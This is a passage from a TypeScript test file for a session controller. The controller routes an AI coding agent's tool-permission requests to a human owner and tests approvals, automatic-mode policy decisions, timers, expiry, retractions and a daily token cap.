    assert.ok(allowed && asked && denied);
    for (const open of [allowed, asked, denied])
      play.send(posted(open.record.id, `1700000000.00${open.record.id.slice(-1)}`));

    const effects = play.send(setMode('auto'));
    assert.equal(words(effects), 'agent_set_mode redraw_control activity decide:allowed decide:denied');
    assert.deepEqual(
      of(effects, 'permit').map((permit) => [permit.callId, permit.decision.allow]),
      [
        [allowed.callId, true],
        [denied.callId, false],
      ],
    );
    assert.deepEqual(
      of(effects, 'approval_outcome').map((outcome) => [outcome.state, outcome.rule]),
      [
        ['allowed', 'command-auto'],
        ['denied', 'edit-outside'],
      ],
    );
    assert.deepEqual(
      of(effects, 'put_approval').map((stored) => [stored.record.state, stored.record.rule]),
      [
        ['allowed', 'command-auto'],
        ['denied', 'edit-outside'],
      ],
    );
    // The one the policy still asks about keeps its card, its timers and the wait.
    assert.deepEqual(
      play.state.approvals.map((open) => open.callId),
      [asked.callId],
    );
    assert.equal(play.stage, 'waiting_approval');
    assert.equal(play.timers.has(`expire:${asked.record.id}`), true);
    assert.equal(play.timers.has(`expire:${allowed.record.id}`), false);
    assert.equal(play.timers.has('turn'), false);
    assert.notEqual(play.state.turn?.waitingSince, undefined);

    // The owner decides it, and the turn goes on.
    assert.equal(
      words(play.send(click(asked.record.id, 'approve'))),
      'decide:approved start:turn activity start:tick',
    );
    assert.equal(play.stage, 'running');
  });

  it('the button that approves and switches to automatic decides the others as the switch does', () => {
    const play = running();
    play.play(ask(requestOf('WebFetch')), ask(requestOf('Bash')), ask(requestOf('Fickle')));
    const [clicked, allowed, denied] = play.state.approvals;
    assert.ok(clicked && allowed && denied);
    const effects = play.send(click(clicked.record.id, 'approve_auto'));
    assert.equal(
      words(effects),
      'decide:approved agent_set_mode redraw_control activity decide:allowed:unposted decide:denied:unposted start:turn activity start:tick',
    );
    assert.deepEqual(
      of(effects, 'permit').map((permit) => [permit.callId, permit.decision.allow]),
      [
        [clicked.callId, true],
        [allowed.callId, true],
        [denied.callId, false],
      ],
    );
    // The owner decided the one that was clicked, the policy the two others.
    assert.deepEqual(
      of(effects, 'put_approval').map((stored) => [stored.record.state, stored.record.rule]),
      [
        ['approved', undefined],
        ['allowed', 'command-auto'],
        ['denied', 'edit-outside'],
      ],
    );
    assert.equal(play.state.record.mode, 'auto');
    assert.equal(play.stage, 'running');
  });

  it('a request with the id of an open one', () => {
    const play = running();
    const first = requestOf('Bash', { id: 'toolu-1' });
    play.send(ask(first));
    const twin = ask(requestOf('Edit', { id: 'toolu-1' }));
    const effects = play.send(twin);
    // Nobody is asked twice about one id: the second is refused and the first stays open.
    assert.equal(words(effects), 'permit:deny log:info');
    assert.deepEqual(permitOf(effects), {
      type: 'permit',
      callId: twin.callId,
      decision: { allow: false, message: denyMessage({ why: 'duplicate' }) },
    });
    assert.deepEqual(permitLog(effects).fields, {
      callId: twin.callId,
      tool: 'Edit',
      kind: 'edit',
      answer: 'deny',
      reason: 'duplicate',
      approvalId: approvalId(play),
    });
    assert.deepEqual(
      play.state.approvals.map((open) => open.request),
      [first],
    );

    // The id is free again once its request is decided. A driver uses the same id in every turn.
    play.send(click(approvalId(play), 'deny'));
    const again = play.send(ask(requestOf('Bash', { id: 'toolu-1' })));
    assert.equal(words(again), 'put:pending say:approval stop:turn activity');
    assert.equal(play.state.approvals.length, 1);
  });

  it('two requests open and one voided', () => {
    const play = running();
    play.pass(MINUTE);
    play.play(ask(requestOf('Bash')), ask(requestOf('Edit')));
    const [first, second] = play.state.approvals;
    assert.ok(first && second);
    play.send(posted(first.record.id));
    const since = play.now;
    play.pass(5 * MINUTE);

    const effects = play.send({ type: 'permission_void', callId: first.callId });
    assert.equal(words(effects), 'decide:cancelled');
    assert.equal(denial(permitOf(effects)), denyMessage({ why: 'cancelled' }));
    // The other request is still open: the turn keeps waiting, and the wait keeps its beginning.
    assert.equal(play.stage, 'waiting_approval');
    assert.deepEqual(
      play.state.approvals.map((open) => open.callId),
      [second.callId],
    );
    assert.equal(play.state.turn?.waitingSince, since);
    assert.equal(play.timers.has('turn'), false);

    // A call that is not open, or was voided before, changes nothing.
    assert.deepEqual(play.send({ type: 'permission_void', callId: first.callId }), []);
    assert.deepEqual(play.send({ type: 'permission_void', callId: 'call-unknown' }), []);

    play.pass(MINUTE);
    const last = play.send({ type: 'permission_void', callId: second.callId });
    assert.equal(words(last), 'decide:cancelled:unposted start:turn activity start:tick');
    assert.equal(play.stage, 'running');
    assert.equal(play.state.turn?.uncountedMs, 6 * MINUTE);
  });

  it('turn_end with a request open', () => {
    const play = waiting();
    play.send(text('I asked and then gave up.'));
    const open = openApproval(play);
    const effects = play.send(completed);
    // The request is decided first, so that its call is answered before the turn is reported over.
    assert.equal(words(effects), 'decide:cancelled done:completed stop:tick stop:turn say:answer start:idle');
    assert.equal(permitOf(effects).callId, open.callId);
    assert.equal(denial(permitOf(effects)), denyMessage({ why: 'cancelled' }));
    assert.equal(sayOf(effects, 'answer').what.text, 'I asked and then gave up.');
    assert.equal(play.stage, 'idle');
    assert.deepEqual(play.state.approvals, []);
    assert.equal(play.state.turn, undefined);
  });

  it('turn_end with more', () => {
    const play = running();
    play.play(text('The first answer.'), agent({ type: 'usage', inputTokens: 10, outputTokens: 5 }));
    play.pass(MINUTE);
    const effects = play.send(turnEnd('completed', { more: true }));
    // The agent holds input no turn has taken up: its turn begins at once, and the session is not idle in between.
    assert.equal(
      words(effects),
      'done:completed stop:tick stop:turn say:answer start:turn start:tick activity',
    );
    assert.equal(play.stage, 'running');
    assert.deepEqual(play.state.turn, startTurn(play.now));
    assert.equal(play.timers.has('idle'), false);
    assert.deepEqual(of(effects, 'timer').slice(-2), [
      { type: 'timer', name: 'turn', ms: LIMITS.turnTimeoutMs },
      { type: 'timer', name: 'tick', ms: TICK_MS },
    ]);

    // The second turn is one of its own: its answer and its numbers are its own.
    play.send(text('The second answer.'));
    const second = play.send(completed);
    assert.equal(words(second), 'done:completed stop:tick stop:turn say:answer start:idle');
    assert.equal(sayOf(second, 'answer').what.text, 'The second answer.');
    assert.equal(only(of(second, 'activity_done'), 'end').finished?.inputTokens, 0);
    assert.equal(play.stage, 'idle');

    // A turn that fails and is followed by another is reported and followed all the same.
    const failing = running();
    const failedThenMore = failing.send(turnEnd('failed', { more: true }));
    assert.equal(
      words(failedThenMore),
      'done:failed stop:tick stop:turn say:turn_failed start:turn start:tick activity',
    );
    assert.equal(failing.stage, 'running');

    // While the agent is being closed, no turn follows.
    const closingNow = stopping();
    assert.equal(
      words(closingNow.send(turnEnd('interrupted', { more: true }))),
      'done:interrupted stop:tick stop:turn',
    );
    assert.equal(closingNow.stage, 'closing');
    assert.equal(closingNow.state.turn, undefined);
  });

  it('a turn the agent starts by itself in idle', () => {
    for (const first of [
      agent({ type: 'turn_start' }),
      text('A command I left running has ended.'),
      agent({ type: 'step', id: 'tool-1', phase: 'start', label: 'Read log.txt' }),
      turnEnd('completed', { more: true }),
    ]) {
      const play = idle();
      play.pass(MINUTE);
      const effects = play.send(first);
      assert.equal(words(effects), 'stop:idle start:turn start:tick activity', first.type);
      assert.equal(play.stage, 'running');
      assert.equal(play.state.turn?.startedAt, play.now);
      assert.equal(play.timers.has('idle'), false);
    }

    const play = idle();
    play.send(agent({ type: 'turn_start' }));
    assert.deepEqual(play.state.turn, startTurn(play.now));
    // What the event carried belongs to the turn it began.
    const written = idle();
    written.send(text('A command I left running has ended.'));
    assert.deepEqual(written.state.turn?.answer, ['A command I left running has ended.']);
    const stepped = idle();
    stepped.send(agent({ type: 'step', id: 'tool-1', phase: 'start', label: 'Read log.txt' }));
    assert.deepEqual(stepped.state.turn?.steps, [{ label: 'Read log.txt', status: 'running' }]);

    // The turn ends like any other.
    const end = written.send(completed);
    assert.equal(words(end), 'done:completed stop:tick stop:turn say:answer start:idle');
    assert.equal(written.stage, 'idle');

    // Without a turn, an end that announces nothing begins nothing; neither does what the agent used.
    const quiet = idle();
    assert.deepEqual(quiet.send(completed), []);
    assert.equal(words(quiet.send(agent({ type: 'usage', inputTokens: 5, outputTokens: 5 }))), 'usage');
    assert.equal(quiet.stage, 'idle');
  });

  it('a request between turns is denied without asking anybody', () => {
    const play = idle();
    const input = ask(requestOf('WebFetch'));
    const effects = play.send(input);
    assert.equal(words(effects), 'permit:deny log:info');
    assert.equal(denial(permitOf(effects)), denyMessage({ why: 'no_turn' }));
    assert.equal(play.stage, 'idle');
    assert.deepEqual(play.state.approvals, []);
  });

  it('timers firing after their reason is gone', () => {
    const fired: [string, () => Play, TimerName][] = [
      ['the idle timer during a turn', running, 'idle'],
      ['the idle timer while the agent closes', closing, 'idle'],
      ['the idle timer of a dormant session', dormant, 'idle'],
      ['the turn timer between turns', idle, 'turn'],
      ['the turn timer during a wait for the owner', waiting, 'turn'],
      ['the turn timer of a turn that is being stopped', stopping, 'turn'],
      ['the turn timer of a dormant session', dormant, 'turn'],
      ['the tick between turns', idle, 'tick'],
      ['the tick during a wait for the owner', waiting, 'tick'],
      ['the tick of a turn that is being stopped', stopping, 'tick'],
      ['the tick of a queued session', queued, 'tick'],
      ['the reminder of an approval nobody knows', waiting, 'remind:apr-none'],
      ['the expiry of an approval nobody knows', waiting, 'expire:apr-none'],
      ['a timer without a name', waiting, 'remind:'],
      ['a timer nobody set', running, untyped<TimerName>('weekly')],
      ['a timer whose name is a number', waiting, untyped<TimerName>(7)],
      ['a timer whose name is missing', running, untyped<TimerName>(undefined)],
    ];
    for (const [what, build, name] of fired) {
      const play = build();
      play.pass(LIMITS.approvalTtlMs + LIMITS.turnTimeoutMs);
      const before = play.state;
      assert.deepEqual(play.send(fire(name)), [], what);
      assert.equal(play.state, before, what);
    }

    // The timers of an approval that was decided, and of one whose card is not posted.
    const decided = waiting();
    const id = approvalId(decided);
    decided.send(click(id, 'deny'));
    decided.pass(LIMITS.approvalTtlMs);
    assert.deepEqual(decided.play(fire(`remind:${id}`), fire(`expire:${id}`)), []);
    const unposted = running();
    unposted.send(ask(requestOf('Bash')));
    unposted.pass(LIMITS.approvalTtlMs);
    assert.deepEqual(
      unposted.play(fire(`remind:${approvalId(unposted)}`), fire(`expire:${approvalId(unposted)}`)),
      [],
    );
    assert.equal(unposted.stage, 'waiting_approval');
  });

  it('a timer that fires early is set again with what is left, and does nothing else', () => {
    const turn = running();
    turn.pass(20 * MINUTE);
    assert.deepEqual(turn.send(fire('turn')), [{ type: 'timer', name: 'turn', ms: 40 * MINUTE }]);
    assert.equal(turn.stage, 'running');

    const approval = waiting();
    const id = approvalId(approval);
    approval.pass(30 * MINUTE);
    assert.deepEqual(approval.send(fire(`expire:${id}`)), [
      { type: 'timer', name: `expire:${id}`, ms: 90 * MINUTE },
    ]);
    assert.equal(approval.stage, 'waiting_approval');

    // A reminder says how long the request has waited, and is not repeated by itself.
    assert.deepEqual(approval.send(fire(`remind:${id}`)), [
      {
        type: 'say',
        what: { kind: 'approval_reminder', approvalId: id, waitedMs: 30 * MINUTE },
        durable: false,
        mention: true,
      },
    ]);
    // An approval that is as old as its lifetime is not reminded of any more: it expires.
    approval.pass(90 * MINUTE);
    assert.deepEqual(approval.send(fire(`remind:${id}`)), []);
  });

  it('wake during a turn', () => {
    const play = running();
    play.pass(50 * MINUTE);
    // The machine sleeps for three hours: the clock moves, the timers do not count the time away.
    play.clock.sleep(180 * MINUTE, 'hold');
    const effects = play.send({ type: 'wake', awayMs: 180 * MINUTE });
    assert.deepEqual(effects, [
      { type: 'say', what: { kind: 'offline_gap', awayMs: 180 * MINUTE }, durable: false, mention: false },
    ]);
    const turn = play.state.turn;
    assert.ok(turn);
    assert.equal(turn.uncountedMs, 180 * MINUTE);
    assert.equal(workedMs(turn, play.now), 50 * MINUTE);

    // The turn has ten minutes of its hour left, whatever the clock says.
    play.pass(9 * MINUTE);
    assert.deepEqual(play.send(fire('turn')), [{ type: 'timer', name: 'turn', ms: MINUTE }]);
    play.pass(MINUTE);
    assert.equal(words(play.send(fire('turn'))), 'agent_stop stop:turn activity');
    assert.deepEqual(play.state.stopping, { reason: 'timeout', cutTurn: true, dropped: 0 });
  });

  it('wake during an approval', () => {
    const play = waiting();
    const id = approvalId(play);
    const postedAt = play.now;
    play.pass(100 * MINUTE);
    play.clock.sleep(600 * MINUTE, 'hold');
    const effects = play.send({ type: 'wake', awayMs: 600 * MINUTE });
    assert.deepEqual(said(effects), [{ kind: 'offline_gap', awayMs: 600 * MINUTE }]);
    // The owner could not answer while the machine was away: the time is given back to the approval.
    assert.equal(openApproval(play).postedAt, postedAt + 600 * MINUTE);
    // It is part of the wait for the owner, and is not left out a second time.
    const turn = play.state.turn;
    assert.ok(turn);
    assert.equal(workedMs(turn, play.now), 0);
    assert.deepEqual(play.send(fire(`expire:${id}`)), [
      { type: 'timer', name: `expire:${id}`, ms: 20 * MINUTE },
    ]);
    play.pass(20 * MINUTE);
    assert.equal(words(play.send(fire(`expire:${id}`))), 'decide:expired agent_stop stop:turn activity');
  });

  it('wake where no turn is in progress says nothing, and time that is no time is not added', () => {
    for (const example of ['dormant', 'queued', 'opening', 'idle', 'closing', 'failed'] as const) {
      const play = EXAMPLES[example]();
      const before = play.state;
      assert.deepEqual(play.send({ type: 'wake', awayMs: 180 * MINUTE }), [], example);
      assert.equal(play.state, before, example);
    }
    for (const awayMs of [
      0,
      -1,
      Number.NaN,
      Number.NEGATIVE_INFINITY,
      Number.POSITIVE_INFINITY,
      untyped<number>('60000'),
    ]) {
      const play = waiting();
      const before = play.state;
      assert.deepEqual(play.send({ type: 'wake', awayMs }), [], String(awayMs));
      assert.equal(play.state, before, String(awayMs));
    }
  });

  it('posted arriving after a stop cancelled the approval still replaces its card', () => {
    const play = running();
    play.send(ask(requestOf('Bash')));
    const open = openApproval(play);
    assert.equal(words(play.send(stop('owner'))), 'decide:cancelled:unposted agent_stop stop:turn activity');
    assert.equal(play.state.decidedEarly.length, 1);
    // The thread is still there, and so will the card be: its buttons must not outlive the request.
    const effects = play.send(posted(open.record.id));
    assert.equal(words(effects), 'outcome:cancelled put:cancelled');
    assert.deepEqual(only(of(effects, 'approval_outcome'), 'outcome').refs, [ref(CARD_TS)]);
    assert.deepEqual(play.state.decidedEarly, []);
  });

  it('posted arriving after the agent has ended still replaces the card of an approval that was decided before, wherever the session stands by then', () => {
    // What decided the request while its card was on its way, what came after, and where the
    // session stands when the card arrives.
    const ways: [how: string, inputs: SessionInput[], stage: Stage][] = [
      ['a shutdown, and the agent has ended', [stop('shutdown'), turnEnd('interrupted'), ended], 'dormant'],
      ['a stop of the owner, and the agent has ended', [stop('owner'), ended], 'dormant'],
      ['a stop of the owner, and a reply waits for its slot', [stop('owner'), reply('m-2'), ended], 'queued'],
      [
        'a stop of the owner, and the next agent is being opened',
        [stop('owner'), reply('m-2'), ended, granted],
        'opening',
      ],
      [
        'a stop of the owner, and the next turn runs',
        [stop('owner'), reply('m-2'), ended, granted, opened],
        'running',
      ],
      ['a death that lost the conversation', [fatal(false), ended], 'failed'],
      ['a death, and the owner dropped the conversation', [fatal(false), fresh, ended], 'dormant'],
    ];
    for (const [how, inputs, stage] of ways) {
      const play = running();
      play.send(ask(requestOf('Bash')));
      const open = openApproval(play);
      play.play(...inputs);
      assert.equal(play.stage, stage, how);
      assert.equal(play.state.decidedEarly.length, 1, how);
      // The card arrives with buttons that decide nothing any more: it is replaced, and its
      // place is stored with the decided record.
      const effects = play.send(posted(open.record.id));
      assert.equal(words(effects), 'outcome:cancelled put:cancelled', how);
      assert.deepEqual(only(of(effects, 'approval_outcome'), 'outcome').refs, [ref(CARD_TS)], how);
      const stored = only(of(effects, 'put_approval'), 'record').record;
      assert.deepEqual([stored.state, stored.message], ['cancelled', ref(CARD_TS)], how);
      assert.deepEqual(play.state.decidedEarly, [], how);
      assert.equal(play.stage, stage, how);
      // Once: a second word about the same place changes nothing.
      assert.deepEqual(play.send(posted(open.record.id)), [], how);
    }
  });

  it('posted arriving after the policy refused the approval names the rule on the card and in the record', () => {
    const play = running();
    play.send(ask(requestOf('Fickle')));
    const open = openApproval(play);
    play.send(setMode('auto'));
    const decidedAt = play.now;
    play.pass(SECOND);
    const effects = play.send(posted(open.record.id));
    // The record that is stored with the place of the card is the decided one, rule included.
    assert.deepEqual(effects, [
      {
        type: 'approval_outcome',
        refs: [ref(CARD_TS)],
        state: 'denied',
        summary: 'Fickle summary',
        rule: 'edit-outside',
      },
      {
        type: 'put_approval',
        record: {
          ...open.record,
          state: 'denied',
          resolvedAt: decidedAt,
          rule: 'edit-outside',
          message: ref(CARD_TS),
        },
      },
    ]);
  });

  it('posted arriving after the approval was decided', () => {
    const play = running();
    play.send(ask(requestOf('Bash')));
    const open = openApproval(play);
    // The owner replies before the card is where it should be.
    const decided = play.send(reply('m-2', 'never mind'));
    assert.equal(words(decided), 'decide:superseded:unposted start:turn activity start:tick');
    assert.equal(play.state.decidedEarly.length, 1);

    // The card arrives with buttons that decide nothing any more: it is replaced, and its place is stored.
    const effects = play.send(posted(open.record.id));
    const record = { ...open.record, state: 'superseded', resolvedAt: play.now, message: ref(CARD_TS) };
    assert.deepEqual(effects, [
      { type: 'approval_outcome', refs: [ref(CARD_TS)], state: 'superseded', summary: 'Bash summary' },
      { type: 'put_approval', record },
    ]);
    assert.deepEqual(play.state.decidedEarly, []);
    // No timer is started for it, and it does not come back as an open approval.
    assert.equal(play.timers.has(`expire:${open.record.id}`), false);
    assert.deepEqual(play.state.approvals, []);
    assert.deepEqual(play.send(posted(open.record.id)), []);
  });

  it('posted and post_failed for one of several approvals that were decided before their cards arrived', () => {
    const play = running();
    play.play(ask(requestOf('Bash')), ask(requestOf('Fickle')), ask(requestOf('WebFetch')));
    const [bash, fickle, web] = play.state.approvals;
    assert.ok(bash && fickle && web);
    // The switch to automatic allows the first and refuses the second before a card is posted; the third stays open.
    play.send(setMode('auto'));
    const owed = (): string[] => play.state.decidedEarly.map((early) => early.id);
    assert.deepEqual(owed(), [bash.record.id, fickle.record.id]);

    // The card of the second arrives first: it shows how the second ended, and the first is still owed its outcome.
    const second = play.send(posted(fickle.record.id, OTHER_TS));
    assert.deepEqual(second[0], {
      type: 'approval_outcome',
      refs: [ref(OTHER_TS)],
      state: 'denied',
      summary: 'Fickle summary',
      rule: 'edit-outside',
    });
    assert.deepEqual(owed(), [bash.record.id]);

    // A card nobody knows, posted or not, changes nothing at all.
    const unchanged = play.state;
    assert.deepEqual(play.send(posted('apr-unknown')), []);
    assert.deepEqual(play.send({ type: 'post_failed', slot: { approval: 'apr-unknown' } }), []);
    assert.equal(play.state, unchanged);

    const first = play.send(posted(bash.record.id));
    assert.deepEqual(first[0], {
      type: 'approval_outcome',
      refs: [ref(CARD_TS)],
      state: 'allowed',
      summary: 'Bash summary',
      rule: 'command-auto',
    });
    assert.deepEqual(owed(), []);
    // The one that is open is still open, and its card is still awaited.
    assert.deepEqual(
      play.state.approvals.map((open) => open.callId),
      [web.callId],
    );

    // A card that cannot be posted forgets the outcome of its own approval, and of no other.
    const failing = running();
    failing.play(ask(requestOf('Bash')), ask(requestOf('Fickle')));
    const [kept, dropped] = failing.state.approvals;
    assert.ok(kept && dropped);
    failing.send(setMode('auto'));
    assert.equal(failing.state.decidedEarly.length, 2);
    assert.deepEqual(failing.send({ type: 'post_failed', slot: { approval: dropped.record.id } }), []);
    assert.deepEqual(
      failing.state.decidedEarly.map((early) => early.id),
      [kept.record.id],
    );
  });

  it('posted for an open approval stores its place, and starts the reminder and the expiry once', () => {
    const play = running();
    play.send(ask(requestOf('Bash')));
    const open = openApproval(play);
    play.pass(MINUTE);
    const effects = play.send(posted(open.record.id));
    const id = open.record.id;
    assert.deepEqual(effects, [
      { type: 'put_approval', record: { ...open.record, message: ref(CARD_TS) } },
      { type: 'timer', name: `remind:${id}`, ms: LIMITS.approvalReminderMs },
      { type: 'timer', name: `expire:${id}`, ms: LIMITS.approvalTtlMs },
    ]);
    assert.equal(openApproval(play).postedAt, play.now);
    // A second report of the same card does not give the approval a longer life.
    play.pass(MINUTE);
    assert.deepEqual(play.send(posted(id, OTHER_TS)), []);
    assert.equal(openApproval(play).postedAt, play.now - MINUTE);
    assert.deepEqual(play.send(posted('apr-unknown')), []);
  });

  it('post_failed for an approval card', () => {
    const play = running();
    play.send(ask(requestOf('Bash')));
    const open = openApproval(play);
    const effects = play.send({ type: 'post_failed', slot: { approval: open.record.id } });
    // The owner cannot decide what cannot be shown: the request is denied, and the owner is told.
    assert.equal(
      words(effects),
      'decide:cancelled:unposted say:approval_unshowable start:turn activity start:tick',
    );
    assert.equal(denial(permitOf(effects)), denyMessage({ why: 'not_shown' }));
    assert.deepEqual(sayOf(effects, 'approval_unshowable'), {
      type: 'say',
      what: { kind: 'approval_unshowable', summary: 'Bash summary' },
      durable: false,
      mention: true,
    });
    assert.equal(play.stage, 'running');
    // No card will come that an outcome could be applied to.
    assert.deepEqual(play.state.decidedEarly, []);
    assert.deepEqual(play.send({ type: 'post_failed', slot: { approval: open.record.id } }), []);

    // With two requests open, the one whose card failed is denied and the other stays open.
    const two = running();
    two.play(ask(requestOf('Bash')), ask(requestOf('Edit')));
    const [first, second] = two.state.approvals;
    assert.ok(first && second);
    const failedSecond = two.send({ type: 'post_failed', slot: { approval: second.record.id } });
    assert.equal(words(failedSecond), 'decide:cancelled:unposted say:approval_unshowable');
    assert.equal(permitOf(failedSecond).callId, second.callId);
    assert.equal(sayOf(failedSecond, 'approval_unshowable').what.summary, 'Edit summary');
    assert.deepEqual(
      two.state.approvals.map((open) => open.callId),
      [first.callId],
    );
    assert.equal(two.stage, 'waiting_approval');
    // A card nobody knows changes nothing.
    assert.deepEqual(two.send({ type: 'post_failed', slot: { approval: 'apr-unknown' } }), []);
    assert.equal(two.state.approvals.length, 1);

    // An approval that was decided before its card failed forgets the outcome it kept for the card.
    const early = running();
    early.send(ask(requestOf('Bash')));
    const id = approvalId(early);
    early.send(reply('m-2'));
    assert.equal(early.state.decidedEarly.length, 1);
    assert.deepEqual(early.send({ type: 'post_failed', slot: { approval: id } }), []);
    assert.deepEqual(early.state.decidedEarly, []);

    // A control card that cannot be posted is logged, and the session goes on.
    const control = running();
    assert.deepEqual(control.send({ type: 'post_failed', slot: 'control' }), [
      {
        type: 'log',
        level: 'warn',
        message: 'the control card could not be posted',
        fields: { stage: 'running' },
      },
    ]);
  });

  it('retract of the only message of a queued session', () => {
    const play = queued();
    const effects = play.send({ type: 'retract', messageId: 'm-1' });
    assert.equal(words(effects), 'say:retracted slot_release done:cancelled stop:tick');
    assert.equal(play.stage, 'dormant');
    assert.equal(play.state.slot, 'none');
    assert.deepEqual(waitingIds(play), []);
    // A slot that was granted meanwhile is given back, and no agent is opened for nothing.
    assert.deepEqual(play.send(granted), [{ type: 'slot_release' }]);
    assert.equal(play.stage, 'dormant');

    // A reply that is taken back leaves the session its place: the first message still waits.
    const two = queued();
    two.send(reply('m-2'));
    assert.equal(words(two.send({ type: 'retract', messageId: 'm-2' })), 'say:retracted');
    assert.equal(two.stage, 'queued');
    assert.deepEqual(waitingIds(two), ['m-1']);

    // A session that waits for a slot with a reply alone gives its place back with the reply.
    const again = new Play(recordOf({ agentSessionId: AGENT_SESSION }));
    again.send(reply('m-2'));
    assert.equal(again.stage, 'queued');
    assert.equal(
      words(again.send({ type: 'retract', messageId: 'm-2' })),
      'say:retracted slot_release done:cancelled stop:tick',
    );
    assert.equal(again.stage, 'dormant');

    // A message that is not waiting any more changes nothing.
    const handed = running();
    assert.deepEqual(handed.send({ type: 'retract', messageId: 'm-1' }), []);
    assert.deepEqual(two.send({ type: 'retract', messageId: 'm-2' }), []);
  });

  it('a first message in automatic mode that the owner corrects while it waits for a slot', () => {
    // `auto: fix it` waits for a slot. The owner corrects it to `ask: fix it`, and the bridge
    // hands in the retraction of the message that is waiting.
    const play = queued({ record: { mode: 'auto' } });
    assert.deepEqual(play.state.controlDrawn, { mode: 'auto' });
    const effects = play.send(retract('m-1'));
    // The task is taken back with the message, and so is the mode the message chose for it.
    assert.equal(words(effects), 'say:retracted slot_release done:cancelled stop:tick redraw_control');
    assert.deepEqual(said(effects), [{ kind: 'retracted', dropped: 0 }]);
    assert.equal(play.stage, 'dormant');
    assert.deepEqual(waitingIds(play), []);
    assert.equal(play.state.record.mode, 'ask');
    assert.deepEqual(play.state.controlDrawn, { mode: 'ask' });
    // The record keeps its agent and its working directory: a later reply starts a conversation
    // there, and its agent is told `ask` and asked about what automatic mode would allow.
    assert.deepEqual([play.state.record.agent, play.state.record.cwd], ['claude', '/work/project']);
    assert.equal(words(play.send(reply('m-2'))), 'slot_request activity');
    play.send(granted);
    const handed = play.send(opened);
    assert.deepEqual(of(handed, 'agent_set_mode'), [{ type: 'agent_set_mode', mode: 'ask' }]);
    assert.deepEqual(sent(handed), ['m-2']);
    assert.equal(words(play.send(ask(requestOf('Bash')))), 'put:pending say:approval stop:turn activity');
    assert.deepEqual(
      play.judged.map((judgement) => judgement.mode),
      ['ask'],
    );
  });

  it('a reply that waits behind a first message the owner takes back', () => {
    const play = queued({ record: { mode: 'auto' } });
    play.play(reply('m-2'), reply('m-3'));
    const effects = play.send(retract('m-1'));
    // The replies were sent to go on with the task that is taken back: they go with it, and the
    // owner is told how many.
    assert.deepEqual(said(effects), [{ kind: 'retracted', dropped: 2 }]);
    assert.deepEqual(waitingIds(play), []);
    assert.equal(play.stage, 'dormant');
    assert.equal(play.state.record.mode, 'ask');
    // Nothing of it runs: a slot that was granted meanwhile is given back, and no agent opens.
    assert.deepEqual(play.send(granted), [{ type: 'slot_release' }]);
    assert.deepEqual(of(play.effects, 'agent_open'), []);
    assert.deepEqual(sent(play.effects), []);
    // The replies are gone for the bridge as well: taking one of them back finds nothing.
    assert.deepEqual(play.send(retract('m-2')), []);
  });

  it('retract while the agent opens leaves an agent with nothing to do: it goes idle', () => {
    const play = opening();
    assert.equal(words(play.send({ type: 'retract', messageId: 'm-1' })), 'say:retracted');
    assert.equal(play.stage, 'opening');
    const effects = play.send(opened);
    assert.equal(words(effects), 'agent_set_mode done:cancelled stop:tick start:idle');
    assert.equal(play.stage, 'idle');
    assert.deepEqual(of(effects, 'timer').at(-1), { type: 'timer', name: 'idle', ms: LIMITS.idleCloseMs });
  });

  it('begin, message and resume on a day whose cap is used up', () => {
    const cap = LIMITS.dailyTokenCap;
    const capped = (kept: number, usedTokens: number = cap): Saying => ({
      kind: 'daily_cap',
      usedTokens,
      capTokens: cap,
      kept,
    });

    // `begin`: the control card is posted and the message waits, as it was handed in. Nothing is
    // queued and no slot is asked for: the session rests with its first message.
    const first = dormant();
    first.tokensToday = cap;
    const begun = first.send(begin());
    assert.equal(words(begun), 'say:control say:daily_cap');
    assert.deepEqual(said(begun)[1], capped(1));
    assert.equal(first.stage, 'dormant');
    assert.equal(first.state.slot, 'none');
    assert.deepEqual(first.state.record.waiting, [firstMessage('m-1')]);

    // `message` at rest: it joins what waits, behind it, and the owner is told how many wait
    // with it. `resume` brings no message: what waits is counted again, and stays as it is.
    const resting = new Play(recordOf({ waiting: [message('m-0')] }));
    resting.tokensToday = cap + 1;
    const kept = resting.send(reply('m-2'));
    assert.equal(words(kept), 'say:daily_cap');
    // The owner is told what the day has used, which can be more than the cap.
    assert.deepEqual(said(kept), [capped(2, cap + 1)]);
    assert.deepEqual(said(resting.send(resume)), [capped(2, cap + 1)]);
    assert.equal(resting.stage, 'dormant');
    assert.deepEqual(waitingIds(resting), ['m-0', 'm-2']);

    // `message` for an agent that is idle: it is kept, and the agent is closed, so that no agent
    // sits idle over a message it is not handed. The session then rests with the message.
    const open = idle();
    open.tokensToday = cap;
    const closed = open.send(reply('m-2'));
    assert.equal(words(closed), 'say:daily_cap agent_close');
    assert.deepEqual(said(closed), [capped(1)]);
    assert.equal(open.stage, 'closing');
    assert.equal(open.state.capped, true);
    assert.deepEqual(waitingIds(open), ['m-2']);
    assert.equal(words(open.send(ended)), 'stop:idle stop:turn stop:tick slot_release');
    assert.equal(open.stage, 'dormant');
    assert.deepEqual(waitingIds(open), ['m-2']);
    // Nothing reached the agent but the message of the turn before.
    assert.deepEqual(sent(open.effects), ['m-1']);

    // `resume` for an agent that is idle: there is no message to keep, and the agent stays open.
    const pressed = idle();
    pressed.tokensToday = cap;
    const told = pressed.send(resume);
    assert.equal(words(told), 'say:daily_cap');
    assert.deepEqual(said(told), [capped(0)]);
    assert.equal(pressed.stage, 'idle');
    assert.deepEqual(waitingIds(pressed), []);
    assert.equal(pressed.timers.has('idle'), true);
    // No continue message was made for it: the next one is the first.
    pressed.tokensToday = 0;
    assert.deepEqual(sent(pressed.send(resume)), [`${MESSAGE_ID_PREFIX}-1`]);

    // One token below the cap, a turn starts.
    const below = idle();
    below.tokensToday = cap - 1;
    assert.equal(
      below.send(reply('m-2')).some((effect) => effect.type === 'agent_send'),
      true,
    );

    // A message that joins a running turn, and one that answers a request, are not affected.
    const turn = running();
    turn.tokensToday = cap;
    assert.equal(words(turn.send(reply('m-2'))), 'agent_send');
    const request = waiting();
    request.tokensToday = cap;
    assert.equal(words(request.send(reply('m-2'))), 'decide:superseded start:turn activity start:tick');
    // Neither is a message for a session that is queued or opening: it waits with the others.
    for (const build of [queued, opening]) {
      const onItsWay = build();
      onItsWay.tokensToday = cap;
      assert.deepEqual(onItsWay.send(reply('m-2')), []);
      assert.deepEqual(waitingIds(onItsWay), ['m-1', 'm-2']);
    }
    // Neither is a turn stopped for tokens: only its timer ends it.
    assert.equal(words(turn.send(agent({ type: 'usage', inputTokens: 10 * cap, outputTokens: 0 }))), 'usage');
    assert.equal(turn.stage, 'running');
  });

  it('a reply on a day whose cap is used up waits with the earlier messages, and continuing hands all of them over', () => {
    const cap = LIMITS.dailyTokenCap;
    // The cap ran out while the task was queued: its first message stays behind.
    const play = opening();
